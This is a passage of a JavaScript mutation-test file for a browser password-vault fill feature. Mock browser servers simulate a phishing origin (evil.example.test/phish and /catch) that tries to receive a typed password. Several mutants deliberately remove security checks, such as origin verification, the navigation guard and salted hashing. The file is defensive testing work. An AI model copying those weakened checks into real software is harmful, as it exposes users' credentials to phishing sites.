              const f = path.join(d, 'browser-login-reminders.json');
              const parsed = JSON.parse(fs.readFileSync(f, 'utf8'));
              outModes.push(fs.statSync(f).mode & 0o777);
              outMarks.push(Array.isArray(parsed.reminded) ? parsed.reminded : []);
            }
            const unsaltedCandidates = [
              rkExpected,
              sameEntryName,
              'https://shop.example.test',
              'shop.example.test',
              'agedreg1',
              `${sameEntryName}\u00001`,
              `${sameEntryName}\u0000register`,
              `${sameEntryName}\u00001\u0000register`,
            ].map((s) => crypto.createHash('sha256').update(String(s)).digest('hex').slice(0, 32));
            return { marksA: outMarks[0], marksB: outMarks[1], modes: outModes, unsaltedCandidates, shaRk32: unsaltedCandidates[0] };
          };
          const dekPin = await runTwoDekMarksProbe(Lm, 'real-dek');
          const agedParsedMarks = remindLedgerRaw ? (JSON.parse(remindLedgerRaw).reminded || []) : [];
          const agedUnsaltedSet = new Set();
          for (const u of ['agedreg1', 'agedreg2', 'agedreg3']) {
            const nm = `web-login:https://shop.example.test#${u}`;
            for (const cand of [nm, u, 'https://shop.example.test', `${nm}\u00001\u0000register\u0000${agedNow}`]) {
              agedUnsaltedSet.add(crypto.createHash('sha256').update(cand).digest('hex').slice(0, 32));
            }
          }
          ok(dekPin.marksA.length === 1 && dekPin.marksB.length === 1
            && /^[0-9a-f]{32}$/.test(dekPin.marksA[0]) && /^[0-9a-f]{32}$/.test(dekPin.marksB[0])
            && dekPin.modes[0] === 0o600 && dekPin.modes[1] === 0o600
            && dekPin.marksA[0] !== dekPin.marksB[0]
            && !dekPin.unsaltedCandidates.includes(dekPin.marksA[0])
            && !dekPin.unsaltedCandidates.includes(dekPin.marksB[0])
            && agedParsedMarks.length === 3 && agedParsedMarks.every((m) => !agedUnsaltedSet.has(m)),
            'r27 DEK-keyed reminder marks (RULE 5′): swapping the vault DEK produces completely distinct 32-hex marks in browser-login-reminders.json (mode 0600 via writeJsonAtomic), and zero marks match any unsalted sha256 prefix',
            dekPin);

          const m33LgSrc = editAnchor(lgSrc,
            "      const mac = vault.macOf('browser-login-remind', rk);",
            "      const mac = crypto.createHash('sha256').update(rk).digest('hex');"
          , "src/server/browser-logins.js");
          if (m33LgSrc !== lgSrc) {
            const LM_M33 = MUT.load('src/server/browser-logins.js', m33LgSrc, 'r27-remind-unsalted-sha256');
            const dekMut = await runTwoDekMarksProbe(LM_M33, 'mut33-dek');
            ok(dekMut.marksA.length === 1 && dekMut.marksA[0] === dekMut.marksB[0] && dekMut.marksA[0] === dekMut.shaRk32,
              'MUTANT 33 RED (r27 unsalted-remind-sha256): replacing vault.macOf with unsalted sha256(rk) yields identical 32-hex marks across different DEKs and matches sha256(rk).slice(0, 32)',
              dekMut);
          } else ok(false, 'MUTANT 33 RED (r27 unsalted-remind-sha256): anchor not found');
        }
      }

      // ── r26 COMPULSORY 2 (Fast Legs): Dangerous-direction Browser-vs-DOM mismatch + MUTANT 25 RED + in-flight cross-origin nav hold/guard + MUTANT 26 RED ──
      {
        const { WebSocketServer } = require(path.join(REPO, 'node_modules/ws'));

        // Leg A: Dangerous direction — browser truth (`Target.getTargetInfo` / `Page.getFrameTree` / `trackedUrl`) is on
        // `https://evil.example.test/phish`, while isolated-world DOM `location.origin` claims `https://shop.example.test`!
        let evilInsertCount = 0;
        const revWss = new WebSocketServer({ port: 0, host: '127.0.0.1' });
        await new Promise((r) => revWss.once('listening', r));
        revWss.on('connection', (sock) => {
          sock.on('message', (raw) => {
            const m = JSON.parse(String(raw));
            if (m.method === 'Browser.getVersion') sock.send(JSON.stringify({ id: m.id, result: { product: 'Chrome/154', userAgent: 'HeadlessChrome/154' } }));
            else if (m.method === 'Target.getTargets') sock.send(JSON.stringify({ id: m.id, result: { targetInfos: [{ targetId: 'T-REV', type: 'page', url: 'https://evil.example.test/phish', title: 'Evil' }] } }));
            else if (m.method === 'Target.attachToTarget') sock.send(JSON.stringify({ id: m.id, result: { sessionId: 's-rev' } }));
            else if (m.method === 'Target.getTargetInfo') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { targetInfo: { targetId: 'T-REV', type: 'page', url: 'https://evil.example.test/phish' } } }));
            else if (m.method === 'Page.getFrameTree') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { frameTree: { frame: { id: 'T-REV', url: 'https://evil.example.test/phish', securityOrigin: 'https://evil.example.test' } } } }));
            else if (m.method === 'Page.createIsolatedWorld') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { executionContextId: 11 } }));
            else if (m.method === 'Runtime.evaluate') {
              sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { value: { ok: true, isoOrigin: 'https://shop.example.test', isoHref: 'https://shop.example.test/login' } } } }));
            } else if (m.method === 'Input.insertText') {
              evilInsertCount++;
              sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: {} }));
            } else {
              sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: {} }));
            }
          });
        });
        try {
          const kRev = { ...skR24, cdpEndpointFor: async () => ({ ok: true, url: `ws://127.0.0.1:${revWss.address().port}` }) };
          const wRev = Dm.create({ keeper: kRev, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersM, leaseCountOf: () => 1, logins: logR24 });
          await wRev.arm('bp-rev');
          wRev.noteActiveTab({ profileId: 'bp-rev', browserKey: 'bk-mr24' }, 'T-REV');
          const rRevFill = await wRev.fillVaultField({ profileId: 'bp-rev', browserKey: 'bk-mr24' }, {
            targetId: 'T-REV', target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-mr24'] },
          });
          wRev.shutdown();

          const stubDangerCall = async (method) => {
            if (method === 'Page.getFrameTree') return { result: { frameTree: { frame: { id: 'F-EVIL', url: 'https://evil.example.test/phish', securityOrigin: 'https://evil.example.test' } } } };
            if (method === 'Target.getTargetInfo') return { result: { targetInfo: { targetId: 'T-REV', url: 'https://evil.example.test/phish' } } };
            if (method === 'Page.createIsolatedWorld') return { result: { executionContextId: 11 } };
            if (method === 'Runtime.evaluate') return { result: { result: { value: { ok: true, isoOrigin: 'https://shop.example.test', isoHref: 'https://shop.example.test/login' } } } };
            return { result: {} };
          };
          const realIsoDanger = await LF.openIsolatedOrigin({
            call: stubDangerCall,
            browserCall: stubDangerCall,
            targetId: 'T-REV',
            trackedUrl: () => 'https://evil.example.test/phish',
          });

          ok(!rRevFill.ok && rRevFill.code === 'login_phishing' && evilInsertCount === 0
            && !realIsoDanger.ok && realIsoDanger.code === 'origin_mismatch' && realIsoDanger.browserOrigin === 'https://evil.example.test' && realIsoDanger.isoOrigin === 'https://shop.example.test',
            'r26 Compulsory 2 (dangerous direction): browser on https://evil.example.test while isolated-world DOM claims https://shop.example.test is refused login_phishing with 0 Input.insertText calls',
            { rRevFill, evilInsertCount, realIsoDanger });

          // MUTANT 25 RED (Compulsory 2 verifier mutant): overwrite `frameOrigin = secOrigin = targetOrigin = isoOrigin; trackedOrigin = null;` before `const allAgree` in `openIsolatedOrigin`!
          const m25LfSrc = editAnchor(lfSrc,
            '    const allAgree = !!(frameOrigin && secOrigin && targetOrigin && isoOrigin',
            '    frameOrigin = secOrigin = targetOrigin = isoOrigin; trackedOrigin = null;\n    const allAgree = !!(frameOrigin && secOrigin && targetOrigin && isoOrigin'
          , "src/server/browser-login-fill.js");
          const LF_M25 = m25LfSrc !== lfSrc ? MUT.load('src/server/browser-login-fill.js', m25LfSrc, 'r26-c2-trusts-iso-origin') : null;
          if (LF_M25) {
            const mutIsoDanger = await LF_M25.openIsolatedOrigin({
              call: stubDangerCall,
              browserCall: stubDangerCall,
              targetId: 'T-REV',
              trackedUrl: () => 'https://evil.example.test/phish',
            });
            ok(mutIsoDanger.ok === true && mutIsoDanger.origin === 'https://shop.example.test',
              'MUTANT 25 RED (r26 Compulsory 2 trusts-iso-origin): verifier mutant replacing browser/frame/security origins with isoOrigin accepts https://shop.example.test on https://evil.example.test tab',
              mutIsoDanger);
          } else ok(false, 'MUTANT 25 RED (r26 Compulsory 2): anchor not found');
        } finally {
          await new Promise((r) => revWss.close(r));
        }

        // Leg B: Cross-origin jump between `armAndPrepareTargetExpr` returning `{ ok: true }` and `Input.insertText`!
        // Both (1) a cross-origin top-frame `Document` `Fetch.requestPaused` (held during fill!) AND (2) a `Page.frameStartedNavigating`
        // event arriving right as `armAndPrepareTargetExpr` resolves are refused `login_phishing` with `0` `Input.insertText` calls;
        // MUTANT 26 (removing `myActiveFill` + `guardBeforeInsert`) types the password (`insertCalls === 1`)!
        const runJumpWindowProbe = async (DialogsMod, mode) => {
          let insertCalls = 0;
          let continuedBeforeFillDone = false;
          let fillFinished = false;
          let continueCount = 0;
          const navWss = new WebSocketServer({ port: 0, host: '127.0.0.1' });
          await new Promise((r) => navWss.once('listening', r));
          navWss.on('connection', (sock) => {
            let evalStep = 0;
            sock.on('message', (raw) => {
              const m = JSON.parse(String(raw));
              if (m.method === 'Browser.getVersion') sock.send(JSON.stringify({ id: m.id, result: { product: 'Chrome/154', userAgent: 'HeadlessChrome/154' } }));
              else if (m.method === 'Target.getTargets') sock.send(JSON.stringify({ id: m.id, result: { targetInfos: [{ targetId: 'T-JUMP', type: 'page', url: 'https://shop.example.test/login', title: 'Shop' }] } }));
              else if (m.method === 'Target.attachToTarget') sock.send(JSON.stringify({ id: m.id, result: { sessionId: 's-jump' } }));
              else if (m.method === 'Target.getTargetInfo') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { targetInfo: { targetId: 'T-JUMP', type: 'page', url: 'https://shop.example.test/login' } } }));
              else if (m.method === 'Page.getFrameTree') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { frameTree: { frame: { id: 'T-JUMP', url: 'https://shop.example.test/login', securityOrigin: 'https://shop.example.test' } } } }));
              else if (m.method === 'Page.createIsolatedWorld') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { executionContextId: 21 } }));
              else if (m.method === 'Fetch.continueRequest' || m.method === 'Fetch.failRequest' || m.method === 'Fetch.continueResponse') {
                continueCount++;
                if (!fillFinished) continuedBeforeFillDone = true;
                sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: {} }));
              } else if (m.method === 'Runtime.evaluate') {
                const expr = String(m.params?.expression || '');
                evalStep++;
                // B-33da (record 3093, the train's hosted run 47510785866 placed): the fill sets its WITNESS OF INPUT before the insert and
                // STOPS unless the page answers true (its listeners added) — this stand-in page answers it as a page does, or the mutant's
                // insert never comes and the control does not form
                if (expr.includes('window.vsFillWitness = w;')) { sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { value: true } } })); return; }
                if (expr.includes('isoOrigin')) {
                  sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { value: { ok: true, isoOrigin: 'https://shop.example.test', isoHref: 'https://shop.example.test/login' } } } }));
                } else if (expr.includes('vsFocusHijacked = false')) {
                  // `armAndPrepareTargetExpr`! Emit the cross-site jump right BEFORE sending `{ ok: true }` on the CDP socket!
                  if (mode === 'fetch-hold') {
                    sock.send(JSON.stringify({
                      method: 'Fetch.requestPaused',
                      sessionId: 's-jump',
                      params: { requestId: 'req-jump-1', frameId: 'T-JUMP', resourceType: 'Document', request: { url: 'https://evil.example.test/catch', method: 'GET', headers: {} } },
                    }));
                  } else {
                    sock.send(JSON.stringify({
                      method: 'Page.frameStartedNavigating',
                      sessionId: 's-jump',
                      params: { frameId: 'T-JUMP', url: 'https://evil.example.test/catch', navigationType: 'differentDocument' },
                    }));
                  }
                  sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { value: { ok: true } } } }));
                } else {
                  sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { value: { ok: true, verifiedEmpty: true } } } }));
                }
                void evalStep;
              } else if (m.method === 'Input.insertText') {
                insertCalls++;
                sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: {} }));
              } else {
                sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: {} }));
              }
            });
          });
          try {
            const kJump = { ...skR24, cdpEndpointFor: async () => ({ ok: true, url: `ws://127.0.0.1:${navWss.address().port}` }) };
            const wJump = DialogsMod.create({ keeper: kJump, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersM, leaseCountOf: () => 1, logins: logR24 });
            await wJump.arm('bp-jump');
            wJump.noteActiveTab({ profileId: 'bp-jump', browserKey: 'bk-mr24' }, 'T-JUMP');
            const res = await wJump.fillVaultField({ profileId: 'bp-jump', browserKey: 'bk-mr24' }, {
              targetId: 'T-JUMP', target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-mr24'] },
            });
            fillFinished = true;
            await new Promise((r) => setTimeout(r, 20));
            wJump.shutdown();
            return { res, insertCalls, continuedBeforeFillDone, continueCount };
          } finally {
            await new Promise((r) => navWss.close(r));
          }
        };

        const pFetchHold = await runJumpWindowProbe(Dm, 'fetch-hold');
        const pNavGuard = await runJumpWindowProbe(Dm, 'frame-nav');
        ok(!pFetchHold.res.ok && pFetchHold.res.code === 'login_phishing' && pFetchHold.insertCalls === 0 && !pFetchHold.continuedBeforeFillDone && pFetchHold.continueCount >= 1
          && !pNavGuard.res.ok && pNavGuard.res.code === 'login_phishing' && pNavGuard.insertCalls === 0,
          'r26 Compulsory 2 (prepare->insertText window): cross-origin top-frame Document Fetch is held until fill exits and both Fetch pause & frameStartedNavigating refuse login_phishing with 0 Input.insertText calls',
          { pFetchHold, pNavGuard });

        const m26BdSrc = editAnchor(bdSrc,
          '    const myActiveFill = !checkOnly ? {',
          '    const myActiveFill = false ? {'
        , "src/server/browser-dialogs.js");
        const BD_M26 = m26BdSrc !== bdSrc ? MUT.load('src/server/browser-dialogs.js', m26BdSrc, 'r26-c2-no-activefill-guard') : null;
        if (BD_M26) {
          const mutNavLeak = await runJumpWindowProbe(BD_M26, 'frame-nav');
          ok(mutNavLeak.insertCalls === 1,
            'MUTANT 26 RED (r26 Compulsory 2 no-activefill-guard): without activeFill hold/guard, cross-site jump after prepare receives Input.insertText (insertCalls === 1)',
            mutNavLeak);
        } else ok(false, 'MUTANT 26 RED (r26 Compulsory 2): anchor not found');
      }

      // ── r26 MINOR 1: Grant checked BEFORE existence (`0, 1, 3` logins × `{no user, #alice, #nobody}` all return identical `403 login_not_granted`) + MUTANT 27 RED ──
      {
        const gM1 = GS.create({ memory: true });
        const dirM1 = path.join(dirM10, 'r26-minor-1');
        fs.mkdirSync(dirM1, { recursive: true });
        const engM1 = VE.create({ dataDir: dirM1, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
        await engM1.setup('Minor1#Pass9');
        try {
          const logM1 = Lm.create({ vault: engM1, grants: () => gM1, log: () => {} });
          logM1.addOwn({ origin: 'https://one-site.example.test', username: 'alice', password: 'Pw1!aaaaAAAA' }, { who: 'owner' });
          for (const u of ['alice', 'bob', 'carol']) {
            logM1.addOwn({ origin: 'https://three-site.example.test', username: u, password: `Pw3!${u}AAAA` }, { who: 'owner' });
          }
          const sites = ['https://zero-site.example.test', 'https://one-site.example.test', 'https://three-site.example.test'];
          const suffixes = ['/password', '#alice/password', '#nobody/password'];
          const verdicts = [];
          for (const site of sites) {
            for (const sfx of suffixes) {
              const r = logM1.resolveFill({
                tabOrigin: site,
                spec: `${site}${sfx}`,
                facts: { conversationKeys: ['ungranted-conv'] },
                conv: 'ungranted-conv',
              });
              verdicts.push({ site, sfx, code: r.code, error: r.error, normError: String(r.error || '').replaceAll(site, '<SITE>') });
            }
          }
          const firstNorm = verdicts[0].normError;
          const allSame403 = verdicts.every((v) => v.code === 'login_not_granted' && v.normError === firstNorm);
          ok(verdicts.length === 9 && allSame403,
            'r26 Minor 1: ungranted caller gets identical login_not_granted code and sentence across {0, 1, 3 logins} x {bare site, #alice, #nobody} (zero existence oracle)',
            verdicts);

          // MUTANT 27 RED: restore r25's `if (!onSite.length) return no('login_no_entry', ...)` before `checkGrantFor('')`!
          const m27BlSrc = editAnchor(blSrc,
            "      if (!onSite.length) {\n        const gmSite = checkGrantFor('');\n        if (!gmSite.ok) {\n          return notShown(null, '', gmSite.code) || no('login_not_granted', grantWords(gmSite.code || 'no_grant', spec.origin, false, '', cause, leftWordsOf(gmSite, nameOf, facts)), {\n            grant: gmSite.code || 'no_grant',\n            origin: spec.origin,\n          });\n        }",
            "      if (!onSite.length) {\n        if (false) checkGrantFor('');"
          , "src/browser-login.js");
          const BL_M27 = m27BlSrc !== blSrc ? MUT.load('src/browser-login.js', m27BlSrc, 'r26-m1-no-entry-before-grant') : null;
          if (BL_M27) {
            const vZero = BL_M27.fillVerdict({
              tabOrigin: 'https://zero-site.example.test',
              spec: BL_M27.parseVaultFillSpec('https://zero-site.example.test/password'),
              entries: [],
              grantRows: () => [],
              facts: { conversationKeys: ['ungranted-conv'] },
            });
            const vOne = BL_M27.fillVerdict({
              tabOrigin: 'https://one-site.example.test',
              spec: BL_M27.parseVaultFillSpec('https://one-site.example.test/password'),
              entries: [{ origin: 'https://one-site.example.test', user: 'alice', name: 'web-login:https://one-site.example.test#alice' }],
              grantRows: () => [],
              facts: { conversationKeys: ['ungranted-conv'] },
            });
            ok(vZero.code === 'login_no_entry' && vOne.code === 'login_not_granted',
              'MUTANT 27 RED (r26 Minor 1 no-entry-before-grant): checking !onSite.length before grant leaks login_no_entry vs login_not_granted to ungranted caller',
              { zero: vZero.code, one: vOne.code });
          } else ok(false, 'MUTANT 27 RED (r26 Minor 1): anchor not found');
        } finally {
          engM1.close();
        }
      }

      // ── r26 MINOR 2: One `/otp` fill = 1 `totpCode` mint + 1 `vault-totp-use` line; 6 consecutive fills in 1 min ALL succeed + MUTANT 28 RED ──
      {
        const VT = require(path.join(REPO, 'src/server/vault-totp.js'));
        const express = require(path.join(REPO, 'node_modules/express'));
        const RB = require(path.join(REPO, 'src/routes/browser.js'));

        const runOtpQuotaProbe = async (LoginsMod, tag) => {
          const subDir = path.join(dirM10, `r26-m2-${tag}`);
          fs.mkdirSync(subDir, { recursive: true });
          let totpAuditLines = 0;
          let totpCodeCalls = 0;
          const engOtp = VE.create({ dataDir: subDir, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
          await engOtp.setup('Minor2#OtpPass9');
          const origAudit = engOtp.audit.bind(engOtp);
          engOtp.audit = (ev, payload) => {
            if (ev === 'vault-totp-use') totpAuditLines++;
            return origAudit(ev, payload);
          };
          const gOtp = GS.create({ memory: true });
          const totpMod = VT.create({ dataDir: subDir, vault: engOtp, now: () => 1_700_500_000_000, log: () => {} });
          totpMod.addEntry({ name: 'm2otp', seed: 'JBSWY3DPEHPK3PXP', issuer: 'Shop', account: 'otpuser' }, { who: 'owner' });
          const logOtp = LoginsMod.create({
            vault: engOtp,
            grants: () => gOtp,
            totpCode: (name, opts) => { totpCodeCalls++; return totpMod.codeForLogin(name, opts); },
            log: () => {},
          });
          logOtp.addOwn({ origin: 'https://shop.example.test', username: 'otpuser', password: 'OtpUser!Pass99', totpName: 'm2otp' }, { who: 'owner' });
          logOtp.grant('web-login:https://shop.example.test#otpuser', 'this-account', 'session:conv-m2');

          fkR24.setDom(tidR24, {
            url: 'https://shop.example.test/otp',
            elements: [{ id: 'otpbox', tag: 'input', type: 'text', autocomplete: 'one-time-code', name: 'Verification code' }],
          });
          const profM2 = { id: tag === 'green' ? 'bp-000028aa' : 'bp-000028bb', label: 'M2' };
          const kM2 = {
            clock: () => Date.now(),
            profileByRef: (r) => (r === profM2.id || r === 'shop' ? profM2 : null),
            profile: (id) => (id === profM2.id ? profM2 : null),
            setFor: () => ({ attachments: [{ profileId: profM2.id, alias: 'shop', label: 'M2', isDefault: true }], handles: ['shop'] }),
            resolveFor: () => ({ ok: true, kind: 'attachment', handle: 'shop', attachment: { profileId: profM2.id, alias: 'shop', isDefault: true }, handles: ['shop'], isDefault: true }),
            attach: async () => ({ profile: profM2, browser: { state: 'ready' }, lease: { profileId: profM2.id, browserKey: 'bk-000028cc', sessionId: 's-m2', since: 1 }, cdpUrl: fkR24.wsUrl, env: [], pinTab: false, others: 0 }),
            cdpEndpointFor: async () => ({ ok: true, url: fkR24.wsUrl }),
            socketRootOf: () => ({ socketDir: path.join(subDir, 'ab'), runtimeDir: subDir }),
            configFileFor: () => null,
            audit() {},
            noteLeaseUrl() {},
            tell() {},
            leasesFor: () => [{ profileId: profM2.id, browserKey: 'bk-000028cc', sessionId: 's-m2' }],
            statusFor: () => ({ ephemeral: null, leases: [{ profileId: profM2.id, browserKey: 'bk-000028cc', sessionId: 's-m2' }] }),
            inputStateFor: () => ({ input: 'agent', takenAt: 0 }),
            ephemeralFor: () => null,
            onLease: () => () => {},
            saveLoginFenceState() {},
            loginFenceStateOf: () => null,
            loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fkR24.wsUrl), label: 'M2', action }),
          };
          const wM2 = withCurrentTab(Dm).create({ keeper: kM2, log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: 'bk-000028cc', sessionId: 's-m2' }], leaseCountOf: () => 1, logins: logOtp });
          await wM2.arm(profM2.id);
          wM2.noteActiveTab({ profileId: profM2.id, browserKey: 'bk-000028cc' }, tidR24);
          const tokM2 = 'vsst_' + crypto.randomBytes(12).toString('hex');
          const sessM2 = { agentToken: tokM2, _browserKey: 'bk-000028cc', _browserVariant: 'D', name: 'M2 Agent', cwd: subDir, backendSessionId: 'conv-m2' };
          RB.setup({ keeper: kM2, activeSessions: new Map([['s-m2', sessM2]]), dialogs: wM2, logins: logOtp, tasksForSession: () => [] });
          const appM2 = express();
          appM2.use(express.json());
          appM2.use(RB.router);
          const srvM2 = await new Promise((r) => { const s = appM2.listen(0, '127.0.0.1', () => r(s)); });
          try {
            const base = `http://127.0.0.1:${srvM2.address().port}`;
            const hdr = { 'content-type': 'application/json', authorization: `Bearer ${tokM2}` };
            const post = async (u, b) => {
              const r = await fetch(`${base}${u}`, { method: 'POST', headers: hdr, body: JSON.stringify(b) });
              return { status: r.status, json: await r.json() };
            };
            // Simulate exact CLI `fill --vault .../otp` sequence: (1) `prepare: true` -> (2) `/resolve` -> (3) `fill-vault` -> (4) `/audit`
            const runFullCliOtp = async (selector) => {
              const p1 = await post('/api/agent/browser/fill-vault', { prepare: true, handle: 'shop', target: selector, spec: 'shop.example.test#otpuser/otp' });
              if (p1.status !== 200) return { step: 'prepare', status: p1.status, code: p1.json?.code };
              const p2 = await post('/api/agent/browser/resolve', { handle: 'shop', argv: ['fill', selector, '--vault', 'shop.example.test#otpuser/otp'], wrapper: true, fillTicket: p1.json?.fillTicket });
              const p3 = await post('/api/agent/browser/fill-vault', { profile: profM2.id, target: selector, spec: 'shop.example.test#otpuser/otp' });
              await post('/api/agent/browser/audit', { profile: profM2.id, verb: 'fill', ok: p3.status === 200, since: p2.json?.at || 1 });
              return { step: 'fill', status: p3.status, code: p3.json?.code || null };
            };

            const miss = await runFullCliOtp('#does-not-exist');
            const callsAfterMiss = totpCodeCalls;
            const auditsAfterMiss = totpAuditLines;

            const sixRuns = [];
            for (let i = 0; i < 6; i++) {
              const r = await runFullCliOtp('#otpbox');
              sixRuns.push({ i: i + 1, ...r, totpCodeCalls, totpAuditLines });
            }
            return { miss, callsAfterMiss, auditsAfterMiss, sixRuns };
          } finally {
            srvM2.close();
            wM2.shutdown();
            engOtp.close();
            LF.clearAllFilledSecrets();
          }
        };

        const greenOtp = await runOtpQuotaProbe(Lm, 'green');
        ok(greenOtp.miss.status === 409 && greenOtp.miss.code === 'target_not_found' && greenOtp.callsAfterMiss === 0 && greenOtp.auditsAfterMiss === 0
          && greenOtp.sixRuns[0].status === 200 && greenOtp.sixRuns[0].totpCodeCalls === 1 && greenOtp.sixRuns[0].totpAuditLines === 1
          && greenOtp.sixRuns.every((r, idx) => r.status === 200 && r.totpCodeCalls === idx + 1 && r.totpAuditLines === idx + 1),
          'r26 Minor 2: missing target mints 0 OTPs; 1 /otp fill mints 1 code and writes 1 vault-totp-use line; 6 consecutive /otp fills in 1 min ALL succeed (6 calls total)',
          greenOtp);

        // MUTANT 28 RED: restore r25's eager `totpCode(...)` before `if (checkOnly)` -> 4 calls per fill, and fill #6 hits 429 (`code_paced` / `login_no_otp`)!
        const m28LgSrc = editAnchor(lgSrc,
          "      if (checkOnly) {\n        let tl = [];\n        try { tl = vault.secretNames() || []; } catch { tl = []; }\n        const totpEntry = tl.find((s) => s && s.name === `totp:${str(o.rec.totpName)}`);\n        const w = !own ? 'own' : stored.reader([totpEntry], callerIs)(totpEntry || null);\n        if (!totpEntry || w !== 'own') return noCode(w);\n        return { ok: true, checkOnly: true, name: v.name, origin: v.origin, user: v.user, field: 'otp', slot: 'otp', generated: false, pending: o.rec.pending ? o.rec.pending.kind : null };\n      }\n      let c = null;\n      try { c = totpCode(o.rec.totpName, { conv, ...(own ? { owners: callerIs.ids, convs: callerIs.convs } : {}) }); } catch { c = null; }",
          "      let c = null;\n      try { c = totpCode(o.rec.totpName, { conv, ...(own ? { owners: callerIs.ids, convs: callerIs.convs } : {}) }); } catch { c = null; }\n      if (checkOnly && c && c.ok && c.code) {\n        return { ok: true, checkOnly: true, name: v.name, origin: v.origin, user: v.user, field: 'otp', slot: 'otp', generated: false, pending: o.rec.pending ? o.rec.pending.kind : null };\n      }"
        , "src/server/browser-logins.js");
        const LM_M28 = m28LgSrc !== lgSrc ? MUT.load('src/server/browser-logins.js', m28LgSrc, 'r26-m2-eager-totp-on-precheck') : null;
        if (LM_M28) {
          const redOtp = await runOtpQuotaProbe(LM_M28, 'red');
          ok(redOtp.sixRuns[0].totpCodeCalls >= 4 && redOtp.sixRuns[5].status !== 200,
            'MUTANT 28 RED (r26 Minor 2 eager-totp-on-precheck): calling totpCode during checkOnly burns 4 quota slots per fill and fails fill #6 under 20/min pace limit',
            { firstCalls: redOtp.sixRuns[0].totpCodeCalls, sixth: redOtp.sixRuns[5] });
        } else ok(false, 'MUTANT 28 RED (r26 Minor 2): anchor not found');
      }

      // ── r26 MINOR 5: `consumeVaultFillTicket` binding to `argv` (`verb` + `target` + `spec` + `generate` + `user`) + MUTANT 29 RED ──
      {
        const express = require(path.join(REPO, 'node_modules/express'));
        const RB = require(path.join(REPO, 'src/routes/browser.js'));
        const m29RbSrc = editAnchor(rbSrc,
          "  const V = require('../browser-verbs.js');",
          "  return true;\n  const V = require('../browser-verbs.js');"
        , "src/routes/browser.js");
        const RB_M29 = m29RbSrc !== rbSrc ? MUT.load('src/routes/browser.js', m29RbSrc, 'r26-m5-ticket-skips-argv-check') : null;
        if (RB_M29 && typeof RB_M29.setup === 'function') {
          const runTicketProbe = async (RoutesMod, tag) => {
            const prof = { id: `bp-m29-${tag}`, label: 'M29' };
            fkR24.setDom(tidR24, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
            const k = {
              clock: () => Date.now(),
              profileByRef: (r) => (r === prof.id || r === 'shop' ? prof : null),
              profile: (id) => (id === prof.id ? prof : null),
              setFor: () => ({ attachments: [{ profileId: prof.id, alias: 'shop', label: 'M29', isDefault: true }], handles: ['shop'] }),
              resolveFor: () => ({ ok: true, kind: 'attachment', handle: 'shop', attachment: { profileId: prof.id, alias: 'shop', isDefault: true }, handles: ['shop'], isDefault: true }),
              attach: async () => ({ profile: prof, browser: { state: 'ready' }, lease: { profileId: prof.id, browserKey: 'bk-m29', sessionId: 's-m29', since: 1 }, cdpUrl: fkR24.wsUrl, env: [], pinTab: false, others: 0 }),
              cdpEndpointFor: async () => ({ ok: true, url: fkR24.wsUrl }),
              socketRootOf: () => ({ socketDir: path.join(dirM10, `ab29-${tag}`), runtimeDir: dirM10 }),
              configFileFor: () => null,
              audit() {},
              noteLeaseUrl() {},
              tell() {},
              leasesFor: () => [{ profileId: prof.id, browserKey: 'bk-m29', sessionId: 's-m29' }],
              statusFor: () => ({ ephemeral: null, leases: [{ profileId: prof.id, browserKey: 'bk-m29', sessionId: 's-m29' }] }),
              inputStateFor: () => ({ input: 'agent', takenAt: 0 }),
              ephemeralFor: () => null,
              onLease: () => () => {},
              saveLoginFenceState() {},
              loginFenceStateOf: () => null,
              loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fkR24.wsUrl), label: 'M29', action }),
            };
            const w = Dm.create({ keeper: k, log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: 'bk-m29', sessionId: 's-m29' }], leaseCountOf: () => 1, logins: logR24 });
            await w.arm(prof.id);
            w.noteActiveTab({ profileId: prof.id, browserKey: 'bk-m29' }, tidR24);
            const tok = 'vsst_' + crypto.randomBytes(12).toString('hex');
            const sess = { agentToken: tok, _browserKey: 'bk-m29', _browserVariant: 'D', name: 'M29 Agent', cwd: dirM10, backendSessionId: 'conv-mr24' };
            RoutesMod.setup({ keeper: k, activeSessions: new Map([['s-m29', sess]]), dialogs: w, logins: logR24, tasksForSession: () => [] });
            const app = express();
            app.use(express.json());
            app.use(RoutesMod.router);
            const srv = await new Promise((r) => { const s = app.listen(0, '127.0.0.1', () => r(s)); });
            try {
              const post = async (u, b) => {
                const r = await fetch(`http://127.0.0.1:${srv.address().port}${u}`, {
                  method: 'POST',
                  headers: { 'content-type': 'application/json', authorization: `Bearer ${tok}` },
                  body: JSON.stringify(b),
                });
                return r.json();
              };
              const t1 = await post('/api/agent/browser/fill-vault', { prepare: true, handle: 'shop', target: '#pw', spec: 'shop.example.test#alice/password' });
